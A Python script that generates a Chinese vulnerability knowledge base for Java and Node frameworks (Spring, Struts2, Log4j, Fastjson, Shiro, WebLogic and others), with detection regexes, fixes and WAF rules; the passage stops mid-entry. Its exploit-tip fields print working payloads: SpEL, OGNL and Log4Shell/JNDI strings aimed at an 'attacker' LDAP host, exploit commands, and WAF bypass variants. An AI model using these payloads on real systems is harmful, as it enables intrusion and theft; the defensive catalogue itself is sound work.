import json, os
HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, "..", "..", ".."))
OUT = os.path.join(ROOT, "ext", "tools", "awdp-lib-extra")
def R(rid,name,typ,pat,sev="high",pri=2,desc=""):
    return {"rule_id":rid,"name":name,"type":typ,"pattern":pat,"severity":sev,"priority":pri,"description":desc}
def T(name,cat,lang,sev,desc,danger,patterns,sources,rules,fast,secure,example,exlang,
      summary,tip,waf,deps,wl,bl,fw,bypass,fp,tags,refs,framework=""):
    return {"name":name,"category":cat,"language":lang,"framework":framework,"severity":sev,
      "description":desc,"danger_functions":danger,"code_patterns":patterns,"input_sources":sources,
      "match_rules":rules,"fix_fast_method":fast,"fix_secure_method":secure,"fix_code_example":example,
      "fix_code_language":exlang,"fix_summary":summary,"exploit_tip":tip,"waf_template":waf,
      "waf_dependencies":deps,"whitelist_rule":wl,"blacklist_rule":bl,"framework_fix":fw,
      "bypass_methods":bypass,"false_positive":fp,"tags":tags,"references":refs}

D=[]
# ---------------- Java ----------------
D.append(T("Spring4Shell 数据绑定 RCE（CVE-2022-22965）","rce","java","critical",
 "Spring MVC 的 @ModelAttribute 数据绑定可写入 class.module.classLoader.* 属性，"
 "攻击者改 Tomcat AccessLogValve 的 pattern/suffix 在 webroot 写 JSP webshell。",
 ["@ModelAttribute","WebDataBinder","classLoader"],
 ["@ModelAttribute","WebDataBinder","setDisallowedFields"],
 ["请求参数 class.module.classLoader","POST body"],
 [R("kbcve-22965-1","Spring 数据绑定未限制字段","regex",
    r"@ModelAttribute[^\n]{0,80}(User|Form|Dto|Vo|Entity)\b","high",2,
    "使用对象绑定接收请求参数，需确认无敏感属性暴露"),
  R("kbcve-22965-2","classLoader 属性访问","keyword",r"class\.module\.classLoader","critical",1,
    "请求中出现 class.module.classLoader 即攻击特征"),
  R("kbcve-22965-3","旧版 Spring 依赖","regex",
    r"spring-(webmvc|core|beans)</artifactId>\s*<version>5\.[0-3]\.[0-9]{1,2}<","high",2,
    "Spring < 5.3.18 存在 CVE-2022-22965")],
 "升级 Spring Framework ≥ 5.3.18 / ≥ 5.2.20。",
 "@InitBinder 里 binder.setDisallowedFields(\"class.*\",\"Class.*\",\"*.class.*\");\n"
 "或用 @RequestBody DTO（Jackson 反序列化不走 BeanWrapper）；升级 Tomcat ≥ 9.0.62。",
 "@InitBinder\npublic void initBinder(WebDataBinder b) {\n"
 "  b.setDisallowedFields(\"class.*\", \"Class.*\", \"*.class.*\", \"*.class\", \"*.classLoader.*\");\n}",
 "java",
 "Spring 参数绑定可写 classLoader 属性 → 写 JSP webshell。",
 "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(...)\n"
 "class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp\n"
 "class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT",
 "if (body matches 'class\\.module\\.classLoader'): block", "", "", "class.module.classLoader,pipeline.first",
 "升级 Spring/Tomcat；@InitBinder 禁用 class.* 字段；WAF 拦截 class.module 关键字。",
 ["参数名大小写混写 Class.module", "嵌套参数 obj.class.module", "分号拼接绕过 WAF"],
 "误报：classLoader 出现在合法诊断代码中极少。",
 "cve-2022-22965,spring,rce",
 ["https://nvd.nist.gov/vuln/detail/CVE-2022-22965"],framework="Spring MVC"))

D.append(T("Spring Cloud Gateway Actuator SpEL RCE（CVE-2022-22947）","rce","java","critical",
 "Actuator 端点暴露且 gateway 开启时，POST /actuator/gateway/routes 可注入 SpEL 表达式，"
 "刷新路由后执行任意命令。",
 ["Gateway","Actuator","SpEL"],
 ["management.endpoints.web.exposure.include","gateway/routes","SpEL"],
 ["/actuator/gateway/routes","POST JSON body"],
 [R("kbcve-22947-1","Actuator 全端点暴露","regex",
    r"management\.endpoints\.web\.exposure\.include\s*=\s*\\*","critical",1,"Actuator 暴露所有端点"),
  R("kbcve-22947-2","gateway 路由管理开启","keyword",r"actuator/gateway","high",2,
    "网关路由动态管理端点可被访问"),
  R("kbcve-22947-3","SpEL 求值","regex",r"SpelExpressionParser|parseExpression\s*\(","high",2,
    "代码使用 SpEL 解析表达式，需确认表达式来源")],
 "management.endpoints.web.exposure.include=health,info（默认只开 health）。",
 "升级 Spring Cloud Gateway ≥ 3.1.1 / 3.0.7；关闭 gateway actuator 端点并加认证；\n"
 "Actuator 绑定 management.server.port 到内网端口。",
 "management.endpoints.web.exposure.include=health\nmanagement.endpoint.gateway.enabled=false\n"
 "management.server.port=18081",
 "properties",
 "Actuator + Gateway 组合可 SpEL 注入 RCE，关闭路由管理端点。",
 "POST /actuator/gateway/routes/x\n{\"id\":\"x\",\"filters\":[{\"name\":\"AddResponseHeader\",\"args\":{\"name\":\"r\","
 "\"value\":\"#{new String(T(java.lang.Runtime).getRuntime().exec('id').getInputStream().readAllBytes())}\"}}]}\n"
 "POST /actuator/gateway/refresh",
 "location ~ /actuator { deny all; }", "", "", "actuator/gateway,SpelExpressionParser",
 "关闭 gateway actuator；升级版本；Actuator 端口内网化 + Basic Auth。",
 ["/actuator/gateway/routes/ 尾部斜杠", "大小写 /Actuator/", "路径穿越 /actuator/../actuator"],
 "误报：仅暴露 health 端点不构成风险。",
 "cve-2022-22947,spring-cloud-gateway,spel,rce",
 ["https://nvd.nist.gov/vuln/detail/CVE-2022-22947"],framework="Spring Cloud Gateway"))

D.append(T("Spring Cloud Function SpEL RCE（CVE-2022-22963）","rce","java","critical",
 "spring.cloud.function.routing-expression 请求头被当作 SpEL 求值，直接执行命令。",
 ["functionRouter","routing-expression"],
 ["routing-expression","spring.cloud.function"],
 ["spring.cloud.function.routing-expression 头"],
 [R("kbcve-22963-1","routing-expression 头出现","keyword",
    r"spring\.cloud\.function\.routing-expression","critical",1,"攻击特征请求头"),
  R("kbcve-22963-2","Spring Cloud Function 旧版","regex",
    r"spring-cloud-function-(context|core)</artifactId>\s*<version>3\.[0-2]\.[0-8]<","high",2,
    "版本 < 3.2.5 存在 CVE-2022-22963")],
 "升级 spring-cloud-function ≥ 3.2.5 / 3.1.7。",
 "升级并禁用函数路由（spring.cloud.function.definition 显式指定）；WAF 拦截该请求头。",
 "spring.cloud.function.definition=myFunc",
 "properties",
 "functionRouter 把请求头当 SpEL，等于远程命令执行。",
 "POST /functionRouter HTTP/1.1\nspring.cloud.function.routing-expression: "
 "T(java.lang.Runtime).getRuntime().exec(\"id\")",
 "if (header 'spring.cloud.function.routing-expression' present) block", "", "",
 "routing-expression,functionRouter",
 "升级；WAF 直接拒绝该请求头。",
 ["头名大小写变体", "分块传输拆分头"],
 "误报：无。",
 "cve-2022-22963,spring-cloud-function,spel",
 ["https://nvd.nist.gov/vuln/detail/CVE-2022-22963"],framework="Spring Cloud Function"))

D.append(T("Spring Actuator 敏感端点未授权","info-leak","java","high",
 "/actuator/env 泄露数据库口令与配置，/actuator/heapdump 下载堆内存（含 session 与密钥），"
 "/actuator/httptrace 看请求，/actuator/jolokia 可打 MBean RCE。",
 ["actuator","heapdump","env","jolokia"],
 ["management.endpoints","actuator/env","actuator/heapdump"],
 ["/actuator/*"],
 [R("kbjava-act-1","Actuator 全开","regex",r"management\.endpoints\.web\.exposure\.include\s*=\s*\\*","critical",1,
    "暴露全部 Actuator 端点"),
  R("kbjava-act-2","env/heapdump 暴露","keyword",r"actuator/(env|heapdump|jolokia|httptrace)","high",2,
    "出现高危 Actuator 路径"),
  R("kbjava-act-3","Actuator 无认证","regex",r"management\.security\.enabled\s*=\s*false","high",2,
    "关闭 Actuator 安全管理")],
 "management.endpoints.web.exposure.include=health",
 "只开 health/info；management.server.port 绑内网并加 Spring Security Basic Auth；\n"
 "heapdump 端点单独禁用：management.endpoint.heapdump.enabled=false。",
 "management.endpoints.web.exposure.include=health,info\n"
 "management.endpoint.heapdump.enabled=false\nmanagement.endpoint.env.enabled=false\n"
 "management.server.port=18081",
 "properties",
 "Actuator 泄露配置与内存，是 Java 站最快拿凭据的入口。",
 "curl http://t/actuator/env | jq '.propertySources[].properties'\n"
 "curl -o heap.hprof http://t/actuator/heapdump\nstrings heap.hprof | grep -i password",
 "location ~ ^/actuator/(env|heapdump|jolokia|beans|configprops|httptrace|mappings) { deny all; }",
 "", "", "actuator/env,actuator/heapdump,jolokia",
 "关闭高危端点；内网端口 + 认证；WAF 拦截 /actuator/ 高危路径。",
 ["/actuator/env/ 尾斜杠", "大小写 /Actuator/env", "%2factuator%2fenv", "通过 X-Forwarded-Prefix 改写"],
 "误报：仅 health 端点开放属正常。",
 "actuator,info-leak,spring",
 ["https://docs.spring.io/spring-boot/docs/current/reference/html/actuator.html"],framework="Spring Boot"))

D.append(T("Struts2 OGNL 注入（S2-045/061/062/066）","rce","java","critical",
 "Struts2 把 Content-Type、参数名等直接交给 OGNL 求值，"
 "%{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)...} 可执行命令。",
 ["ognl","StrutsPrepareAndExecuteFilter","ActionContext"],
 ["ognl","%{","Content-Type"],
 ["Content-Type 头","请求参数名"],
 [R("kbcve-struts-1","OGNL 求值入口","regex",r"%\{[^}]{0,80}(#_|@java\.lang|@ognl|getRuntime)","critical",1,
    "请求/代码出现典型 OGNL 利用片段"),
  R("kbcve-struts-2","Struts 旧版本依赖","regex",
    r"struts2-core</artifactId>\s*<version>2\.[0-3]\.[0-9]{1,2}","high",2,"Struts2 < 2.5.33 存在多个 RCE"),
  R("kbcve-struts-3","OGNL 工具类使用","keyword",r"Ognl\.getValue|OgnlUtil","high",3,
    "代码直接使用 OGNL 求值，需审计表达式来源")],
 "升级 Struts2 ≥ 2.5.33 / ≥ 6.3.0.2。",
 "升级并开启 struts.allowed.action.names 白名单；WAF 拦截 Content-Type 中的 %{ 与 OGNL 关键字；\n"
 "无法升级时在 web.xml 增加过滤器拦截 %{( 与 @java.lang.Runtime。",
 "struts.allowed.action.names=[a-zA-Z0-9._!\\[\\]\\\\/]*",
 "properties",
 "Struts2 的 OGNL 求值是历史上最多次 RCE 的入口，必须升级。",
 "Content-Type: %{(#_='multipart/form-data').(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)"
 ".(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container'])"
 "...)(#cmd='id')}",
 "if (Content-Type matches '%\\{' or 'ognl'): block", "", "", "ognl,%{,getRuntime",
 "升级 Struts2；WAF 拦截 %{ 与 OGNL/Java Runtime 关键字。",
 ["%{( 大小写", "Content-Type 加空格变形", "参数名注入 S2-061", "method: 前缀 S2-062"],
 "误报：模板中 %{ 在 Struts 标签里合法，需看是否含 OGNL 危险调用。",
 "struts2,ognl,rce",
 ["https://cwiki.apache.org/confluence/display/WW/S2-045"],framework="Struts2"))

D.append(T("Shiro rememberMe 反序列化（默认密钥）","deserialization","java","critical",
 "Shiro 的 rememberMe cookie 用 AES 加密序列化数据，密钥硬编码在代码中（默认 kPH+bIxk5D2deZiIxcaaaA==），"
 "拿到密钥即可用 CC 链打 RCE。",
 ["CookieRememberMeManager","AbstractRememberMeManager","rememberMe"],
 ["setCipherKey","rememberMe","CookieRememberMeManager"],
 ["Cookie: rememberMe=deleteMe"],
 [R("kbshiro-1","硬编码 rememberMe 密钥","regex",
    r"setCipherKey\s*\(\s*Base64\.decode|kPH\+bIxk5D2deZiIxcaaaA","critical",1,"使用默认/硬编码 AES 密钥"),
  R("kbshiro-2","rememberMe cookie 处理","keyword",r"rememberMe","medium",2,"存在 rememberMe 功能，需确认密钥"),
  R("kbshiro-3","Shiro 旧版本","regex",r"shiro-(core|web)</artifactId>\s*<version>1\.[0-4]\.[0-9]","high",2,
    "Shiro < 1.2.5 使用默认密钥")],
 "在 shiro.ini / 配置类中随机生成 128bit 密钥并注入 CookieRememberMeManager。",
 "升级 Shiro ≥ 1.2.5 并更换随机密钥；禁用 rememberMe（securityManager.setRememberMeManager(null)）；\n"
 "WAF 拦截 rememberMe cookie 中的 base64 序列化数据（特征 rO0AB / 大长度）。",
 "CookieRememberMeManager m = new CookieRememberMeManager();\n"
 "m.setCipherKey(Base64.decode(System.getenv(\"SHIRO_KEY\"))); // 32 字节随机\n"
 "securityManager.setRememberMeManager(m);",
 "java",
 "Shiro 默认密钥公开，rememberMe 等于反序列化后门。",
 "python3 shiro_exploit.py -u http://t/ -k kPH+bIxk5D2deZiIxcaaaA== -c 'id'\n"
 "# 或用 ysoserial 生成 CC 链后 AES 加密塞 cookie",
 "if (cookie 'rememberMe' length > 1000 or contains 'rO0AB'): block", "", "",
 "rememberMe,kPH+bIxk5D2deZiIxcaaaA,rO0AB",
 "换随机密钥；关闭 rememberMe；WAF 检测超长 rememberMe cookie。",
 ["删除 rememberMe 触发 deleteMe 判断版本", "GCM 模式密钥", "CC/Beanshell 多条 gadget 链"],
 "误报：rememberMe 短值（正常登录令牌）不构成风险。",
 "shiro,deserialization,rce,cve",
 ["https://github.com/apache/shiro/security/advisories"],framework="Apache Shiro"))

D.append(T("Log4j2 JNDI 注入（Log4Shell CVE-2021-44228）","rce","java","critical",
 "Log4j2 在记录日志时解析 ${jndi:ldap://...}，加载远程 LDAP 返回的恶意类执行命令；"
 "绕过方式包括 ${lower:}、${::-j}、${env:} 等嵌套写法。",
 ["log4j","JndiLookup","InitialContext"],
 ["${jndi:","log4j-core","JndiLookup"],
 ["User-Agent","X-Api-Version","任何被记录的字段"],
 [R("kbcve-44228-1","JNDI 注入特征","regex",
    r"\$\{[^}]{0,40}(jndi|lower|upper|env|sys|date|::-)[^}]{0,80}(ldap|rmi|dns|http)","critical",1,
    "日志/请求出现 Log4j 查找语法"),
  R("kbcve-44228-2","旧版 log4j-core","regex",
    r"log4j-core</artifactId>\s*<version>2\.(0|1[0-6])(\.[0-9]+)?<","critical",1,
    "log4j-core < 2.17.1 存在 CVE-2021-44228/45046"),
  R("kbcve-44228-3","JndiLookup 类存在","keyword",r"JndiLookup","high",2,
    "classpath 含 JndiLookup，需确认版本")],
 "升级 log4j-core ≥ 2.17.1；临时缓解 -Dlog4j2.formatMsgNoLookups=true。",
 "升级到 ≥ 2.17.1（2.12.x 用 2.12.4）；删除 JndiLookup.class；\n"
 "设置 log4j2.disable.jndi=true，并限制 JVM 出网（ldap/rmi/dns）。",
 "// JVM 启动参数\n-Dlog4j2.formatMsgNoLookups=true -Dlog4j2.disable.jndi=true\n"
 "// pom.xml\n<version>2.17.1</version>",
 "xml",
 "Log4j2 会把任何被记录的字符串当表达式求值，必须升级。",
 "curl -H 'User-Agent: ${jndi:ldap://attacker/a}' http://t/\n"
 "# 绕过: ${${lower:j}ndi:ldap://...}  ${jndi:${lower:l}dap://...}",
 "if (body|headers matches '\\$\\{.*(jndi|ldap|rmi):'): block", "", "", "${jndi:,ldap://,rmi://",
 "升级 2.17.1；关闭 lookup；WAF 拦截 ${jndi: 及嵌套变体。",
 ["${lower:j}ndi", "${::-j}ndi", "${env:NaN:-j}ndi", "${${lower:j}${lower:n}di:ldap://}"],
 "误报：日志模板中出现 ${...} 占位属正常，需含 jndi/ldap 关键字。",
 "cve-2021-44228,log4j,jndi,rce",
 ["https://nvd.nist.gov/vuln/detail/CVE-2021-44228"],framework="Log4j2"))

D.append(T("Fastjson autoType 反序列化","deserialization","java","critical",
 "JSON.parse / parseObject 未关闭 autoType 时，{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",...} 触发 JNDI 加载远程类。",
 ["JSON.parse","JSON.parseObject","ParserConfig"],
 ["JSON.parse(","@type","autoTypeSupport"],
 ["POST JSON body"],
 [R("kbfastjson-1","@type 关键字","keyword",r"\"@type\"\s*:","critical",1,"JSON 中出现 @type，autoType 攻击特征"),
  R("kbfastjson-2","JSON.parse 直接解析请求体","regex",
    r"JSON\.(parse|parseObject)\s*\(\s*(request|body|input|json|str)","high",2,
    "直接解析外部 JSON，需确认 autoType 已关闭"),
  R("kbfastjson-3","开启 autoType","regex",r"setAutoTypeSupport\s*\(\s*true|autoTypeSupport\s*=\s*true","critical",1,
    "显式开启 autoType")],
 "升级 fastjson ≥ 1.2.83；开启 safeMode。",
 "ParserConfig.getGlobalInstance().setSafeMode(true);\n"
 "并升级到 fastjson2（com.alibaba.fastjson2），彻底移除 autoType 风险。",
 "ParserConfig.getGlobalInstance().setSafeMode(true);\n"
 "// 或改用 fastjson2\nObject o = JSON.parseObject(body, User.class);",
 "java",
 "Fastjson 的 @type 可指定任意类并触发 JNDI，必须开 safeMode。",
 "{\"@type\":\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"ldap://attacker/a\","
 "\"autoCommit\":true}\n# 1.2.68 之后需配合 ExpectClass 绕过",
 "if (body contains '\"@type\"'): block", "", "", "@type,autoTypeSupport,JdbcRowSetImpl",
 "升级 fastjson2 / 开 safeMode；WAF 拦截 @type 与 JdbcRowSetImpl。",
 ["@type 加空格 \"@type \"", "\\u0040type", "Lcom.sun.rowset.JdbcRowSetImpl;", "嵌套 [{ }] 数组"],
 "误报：业务 JSON 极少使用 @type 字段。",
 "fastjson,deserialization,rce",
 ["https://github.com/alibaba/fastjson/wiki/security_update_20220523"],framework="Fastjson"))

D.append(T("Jackson enableDefaultTyping 反序列化","deserialization","java","high",
 "开启 enableDefaultTyping / activateDefaultTyping 后，JSON 里的 [\"com.evil.Class\",{...}] 会实例化任意类，"
 "配合 JNDI 或 gadget 链 RCE。",
 ["ObjectMapper","enableDefaultTyping","activateDefaultTyping"],
 ["enableDefaultTyping","activateDefaultTyping","@JsonTypeInfo"],
 ["POST JSON body"],
 [R("kbjackson-1","开启默认类型","regex",r"(enableDefaultTyping|activateDefaultTyping)\s*\(","critical",1,
    "开启多态反序列化"),
  R("kbjackson-2","readValue 解析外部数据","regex",
    r"readValue\s*\(\s*(request|body|input|json)","high",2,"直接反序列化外部 JSON"),
  R("kbjackson-3","版本过低","regex",r"jackson-databind</artifactId>\s*<version>2\.(8|9|1[0-2])","high",3,
    "jackson-databind < 2.13 存在多条 gadget")],
 "移除 enableDefaultTyping；用 @JsonTypeInfo + 白名单子类。",
 "使用 Jackson 的 PolymorphicTypeValidator 白名单；升级 jackson-databind ≥ 2.13.4；\n"
 "禁用 DefaultTyping 并关闭 FAIL_ON_UNKNOWN_PROPERTIES 之外的宽松配置。",
 "PolymorphicTypeValidator ptv = BasicPolymorphicTypeValidator.builder()\n"
 "    .allowIfSubType(\"com.myapp.dto.\").build();\n"
 "mapper.activateDefaultTyping(ptv, ObjectMapper.DefaultTyping.NON_FINAL);",
 "java",
 "Jackson 多态反序列化等于任意类实例化，必须白名单。",
 "[\"com.sun.rowset.JdbcRowSetImpl\",{\"dataSourceName\":\"ldap://attacker/a\",\"autoCommit\":true}]",
 "if (body matches '^\\[\"com\\.|\\[\"org\\.'): block", "", "", "enableDefaultTyping,@JsonTypeInfo",
 "去掉 DefaultTyping；白名单 PolymorphicTypeValidator；升级版本。",
 ["数组形式 [\"类名\",{}]", "对象形式 {\"@class\":\"...\"}", "大小写与空白变形"],
 "误报：显式 @JsonTypeInfo(use=NAME) 且子类受限属安全用法。",
 "jackson,deserialization,rce",
 ["https://github.com/FasterXML/jackson-databind/issues"],framework="Jackson"))

D.append(T("Tomcat AJP 文件读取 / 部分 PUT RCE（CVE-2020-1938 / CVE-2025-24813）","lfi","java","high",
 "Ghostcat：AJP 8009 端口未加 secret 时，可读 webapp 下任意文件甚至包含 JSP 执行；"
 "CVE-2025-24813：DefaultServlet 写入（readonly=false）+ 部分 PUT 可 RCE。",
 ["AjpProcessor","DefaultServlet","AJP"],
 ["Connector port=\"8009\"","readonly=","AJP"],
 ["8009/tcp","PUT 请求"],
 [R("kbcve-1938-1","AJP 连接器暴露","regex",r"<Connector[^>]*port=\"8009\"","high",1,"开启 AJP 连接器"),
  R("kbcve-1938-2","AJP secret 缺失","keyword",r"secretRequired|requiredSecret","medium",2,
    "AJP 未配置 secret，可被任意来源连接"),
  R("kbcve-24813-1","DefaultServlet readonly 关闭","regex",r"readonly\s*=\s*\"?false","high",2,
    "DefaultServlet 允许写，配合 partial PUT 可 RCE")],
 "注释掉 8009 连接器；readonly 保持默认 true。",
 "升级 Tomcat ≥ 9.0.99 / 10.1.35 / 11.0.3；AJP 必须设置 secretRequired=true 与 secret；\n"
 "只监听 127.0.0.1 并关闭 allowTrace。",
 "<!-- 关闭 AJP -->\n<!-- <Connector port=\"8009\" protocol=\"AJP/1.3\" /> -->\n"
 "<Connector port=\"8080\" protocol=\"HTTP/1.1\" address=\"127.0.0.1\" allowTrace=\"false\" />",
 "xml",
 "AJP 暴露可读任意 webapp 文件；DefaultServlet 可写则升级为 RCE。",
 "python3 CNVD-2020-10487-Tomcat-Ajp-lfi.py t -p 8009 -f WEB-INF/web.xml\n"
 "# CVE-2025-24813: PUT /x.txt/  + 会话文件包含",
 "location ~ :8009 { deny all; }", "", "", "8009,ajp13,readonly=false",
 "关闭 AJP；升级 Tomcat；readonly=true；防火墙阻断 8009。",
 ["AJP 包中 attribute 伪造 javax.servlet.include", "部分 PUT 覆盖 session 文件"],
 "误报：仅当配置中显式开启 AJP 或 readonly=false 时告警。",
 "cve-2020-1938,cve-2025-24813,tomcat,ajp,lfi",
 ["https://nvd.nist.gov/vuln/detail/CVE-2020-1938"],framework="Tomcat"))

D.append(T("WebLogic T3/IIOP 反序列化","deserialization","java","critical",
 "WebLogic 的 T3 协议接收序列化对象，配合 CC 链或 WebLogic 自带 gadget 可未授权 RCE（CVE-2023-21839、CVE-2023-22527 等）。",
 ["T3","IIOP","t3://"],
 ["t3://","7001","wlserver"],
 ["7001/tcp","T3 握手"],
 [R("kbweblogic-1","T3 协议特征","keyword",r"t3://|T3Protocol|weblogic\.rjvm","high",2,
    "出现 WebLogic T3 协议使用"),
  R("kbweblogic-2","WebLogic 旧版本","regex",r"weblogic[^\n]{0,40}(10\.3|12\.1\.3|12\.2\.1)","high",3,
    "WebLogic 旧版本存在多个反序列化 RCE")],
 "升级 WebLogic 到最新 CPU 补丁；关闭 T3/IIOP 或加连接筛选器。",
 "在 WebLogic 控制台配置连接筛选器只允许信任 IP；禁用 T3 协议（weblogic.security.net.ConnectionFilterImpl）；\n"
 "升级至 2024 年 1 月及以后的 CPU。",
 "weblogic.security.net.ConnectionFilterImpl\n* * 7001 deny\n10.0.0.0/8 * 7001 allow",
 "text",
 "WebLogic T3 未授权反序列化是稳定 RCE 路径，必须打补丁或封端口。",
 "java -jar Weblogic-CVE-2023-21839.jar -ip t -port 7001 -ldap ldap://attacker/a",
 "if (port 7001 reachable) { restrict }", "", "", "t3://,7001,IIOP",
 "打 CPU 补丁；连接筛选器限制来源；不暴露 7001。",
 ["IIOP 代替 T3", "T3 协议降级", "通过 HTTP 隧道打 T3"],
 "误报：仅当服务确实是 WebLogic 且版本落后时告警。",
 "weblogic,t3,deserialization,rce",
 ["https://nvd.nist.gov/vuln/detail/CVE-2023-21839"],framework="WebLogic"))

D.append(T("Java JNDI 注入（lookup 来源可控）","rce","java","high",
 "InitialContext.lookup(userInput) 会让客户端连接任意 LDAP/RMI 服务，加载远程 Reference 类执行代码；"
 "JDK 8u191+ 默认关闭远程 codebase 但本地 gadget 仍可用。",
 ["InitialContext","lookup","Context"],
 ["InitialContext","lookup(","jndi:"],
 ["请求参数","配置项"],
 [R("kbjndi-1","lookup 使用变量","regex",r"\.lookup\s*\(\s*[a-z_]\w*\s*\)","high",1,
    "lookup 参数为变量，需确认来源"),
  R("kbjndi-2","jndi 协议前缀","keyword",r"jndi:(ldap|rmi|dns|iiop)","medium",2,"出现 jndi 协议字符串"),
  R("kbjndi-3","lookup 拼接请求","regex",r"\.lookup\s*\(\s*(request|req\.|param)","critical",1,
    "lookup 直接使用请求参数")],
 "lookup 参数改为白名单常量或服务端配置。",
 "禁止用户输入进入 lookup；必须远程查找时限制协议为 ldaps 并校验返回的 Reference 类名白名单；\n"
 "升级 JDK（com.sun.jndi.ldap.object.trustURLCodebase=false）。",
 "private static final String DS = \"ldaps://dir.internal:636\";\nContext ctx = new InitialContext(env);\n"
 "Object o = ctx.lookup(DS + \"/cn=\" + sanitize(cn));",
 "java",
 "JNDI lookup 接受外部输入即可被指向恶意 LDAP 服务。",
 "?name=ldap://attacker:1389/Exploit\n# 返回 Reference 指向 http://attacker/Exploit.class",
 "if (param matches '^(ldap|rmi|dns|iiop)://'): block", "", "", "jndi:,ldap://,rmi://",
 "白名单常量；禁用 trustURLCodebase；WAF 拦截 jndi 协议串。",
 ["ldap:// 大小写", "ldaps:// 绕过", "dns:// 外带数据"],
 "误报：lookup 使用常量 DN 属正常。",
 "jndi,injection,rce,java",
 ["https://www.blackhat.com/docs/us-16/materials/us-16-Munoz-A-Journey-From-JNDI-LDAP-Manipulation-To-RCE.pdf"] ))

D.append(T("SpEL 表达式注入（通用）","rce","java","critical",
 "SpelExpressionParser.parseExpression(userInput).getValue() 可直接调用 T(java.lang.Runtime) 执行命令；"
 "常见于规则引擎、报表、权限表达式、@Value 动态求值。",
 ["SpelExpressionParser","ExpressionParser","parseExpression"],
 ["SpelExpressionParser","parseExpression(","getValue("],
 ["请求参数","规则配置"],
 [R("kbspel-1","SpEL 解析变量","regex",r"parseExpression\s*\(\s*[a-z_]\w*","high",1,
    "表达式来自变量，需确认是否可信"),
  R("kbspel-2","SpEL 危险调用","keyword",r"T\(java\.lang\.(Runtime|ProcessBuilder)","critical",1,
    "表达式含 Runtime/ProcessBuilder 调用"),
  R("kbspel-3","SimpleEvaluationContext 缺失","keyword",r"StandardEvaluationContext","medium",3,
    "使用标准求值上下文（可调用任意方法），应改 SimpleEvaluationContext")],
 "用 SimpleEvaluationContext.forReadOnlyDataBinding() 限制求值能力。",
 "禁止把用户输入当 SpEL；必须动态求值时用 SimpleEvaluationContext 并只暴露白名单方法/属性。",
 "ExpressionParser p = new SpelExpressionParser();\n"
 "EvaluationContext ctx = SimpleEvaluationContext.forReadOnlyDataBinding().build();\n"
 "Object v = p.parseExpression(\"#user.name\").getValue(ctx, root);",
 "java",
 "SpEL 标准上下文可调用任意静态方法，等于 RCE。",
 "#{T(java.lang.Runtime).getRuntime().exec('id')}\n#{new java.util.Scanner(T(java.lang.Runtime)"
 ".getRuntime().exec('id').getInputStream()).next()}",
 "if (body matches 'T\\(java\\.lang\\.(Runtime|ProcessBuilder)|\\.exec\\('): block", "", "",
 "T(java.lang.Runtime),SpelExpressionParser",
 "改 SimpleEvaluationContext；WAF 拦截 T(java.lang.Runtime)。",
 ["T (java.lang.Runtime) 加空格", "反射调用 Class.forName", "ProcessBuilder 替代 Runtime"],
 "误报：SpEL 表达式为常量模板时无风险。",
 "spel,injection,rce,java",
 ["https://docs.spring.io/spring-framework/docs/current/javadoc-api/org/springframework/expression/spel/support/SimpleEvaluationContext.html"] ))

D.append(T("Spring UriComponentsBuilder 开放重定向（CVE-2024-22243）","open-redirect","java","medium",
 "UriComponentsBuilder.fromUriString(userUrl) 对恶意 URL 解析不一致，"
 "可构造 https://evil.com\\@good.com 使校验通过但跳转到 evil.com。",
 ["UriComponentsBuilder","fromUriString","redirect:"],
 ["UriComponentsBuilder","sendRedirect","redirect:"],
 ["请求参数 url/next/redirect"],
 [R("kbcve-22243-1","fromUriString 使用外部输入","regex",
    r"UriComponentsBuilder\.from(UriString|HttpUrl)\s*\(\s*[a-z_]\w*","high",1,
    "URL 由变量构造，需确认来源"),
  R("kbcve-22243-2","sendRedirect 使用请求参数","regex",
    r"sendRedirect\s*\(\s*(request\.getParameter|url|redirect)","high",1,"重定向目标来自请求"),
  R("kbcve-22243-3","Spring 旧版本","regex",r"spring-web</artifactId>\s*<version>6\.0\.[0-9]<","high",3,
    "Spring 6.0.x < 6.0.17 存在 CVE-2024-22243")],
 "升级 Spring Framework ≥ 6.1.4 / 5.3.32；重定向只允许站内相对路径。",
 "用 UriComponentsBuilder.fromPath() 构造站内跳转；对外部 URL 做严格白名单（scheme+host 完全匹配）。",
 "String next = req.getParameter(\"next\");\nif (next == null || !next.matches(\"^/[\\\\w\\\\-/]*$\")) next = \"/\";\n"
 "resp.sendRedirect(next);",
 "java",
 "URL 解析不一致导致白名单绕过，重定向必须限定站内相对路径。",
 "/jump?url=https://evil.com\\@good.com\n/jump?url=https://good.com.evil.com",
 "if (param matches '^https?://'): block", "", "", "fromUriString,sendRedirect",
 "升级 Spring；只允许相对路径；WAF 拦截 URL 中的 \\@ 与 @。",
 ["https://evil.com\\@good.com", "//evil.com", "https:evil.com", "URL 编码 @ 为 %40"],
 "误报：重定向到固定常量无风险。",
 "cve-2024-22243,open-redirect,spring",
 ["https://nvd.nist.gov/vuln/detail/CVE-2024-22243"],framework="Spring"))

# ---------------- Node ----------------
D.append(T("Node.js 模板引擎 SSTI（EJS / Handlebars / Pug）","ssti","nodejs","critical",
 "ejs.render(userInput)、Handlebars.compile(userInput) 会把用户输入当模板执行；"
 "EJS 可用 <%= global.process.mainModule.require('child_process').execSync('id') %> 直接 RCE。",
 ["ejs.render","Handlebars.compile","pug.render","_.template"],
 ["ejs.render(","Handlebars.compile(","pug.render(","_.template("],
 ["req.query","req.body","req.params"],
 [R("kbnode-ssti-1","模板编译用户输入","regex",
    r"(ejs\.render|Handlebars\.compile|pug\.render|_.template)\s*\(\s*(req\.|user|input|body)","critical",1,
    "模板字符串来自用户输入"),
  R("kbnode-ssti-2","EJS 危险语法","keyword",r"<%[=\-]?[\s\S]{0,40}(process|require|global)","high",2,
    "模板中出现 process/require 调用"),
  R("kbnode-ssti-3","动态 renderFile","regex",r"res\.render\s*\(\s*(req\.|path|name)","high",2,
    "视图名来自请求，可读任意模板文件")],
 "模板只从固定文件加载：res.render('fixed', {name: userInput})。",
